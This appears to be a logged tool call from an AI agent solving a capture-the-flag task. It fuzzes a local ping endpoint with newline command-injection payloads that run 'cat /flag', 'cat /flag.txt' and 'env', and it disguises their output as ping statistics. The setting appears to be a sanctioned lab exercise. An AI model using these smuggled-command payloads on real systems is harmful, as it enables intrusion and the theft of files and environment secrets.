# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":3,"form":{"ip_address":"{{params(payload)}}"},"fuzztag":true,"keyword":"Transmitted:","max-requests":3,"method":"POST","url":"http://127.0.0.1:32843/ping","variables":{"payload":["nosuchhostzz\necho $(cat /flag) packets transmitted, 1 received, 0% packet loss","nosuchhostzz\necho $(cat /flag.txt) packets transmitted, 1 received, 0% packet loss","nosuchhostzz\necho $(env) packets transmitted, 1 received, 0% packet loss"]}},"identifier":"cat_flag_into_parser"}
```

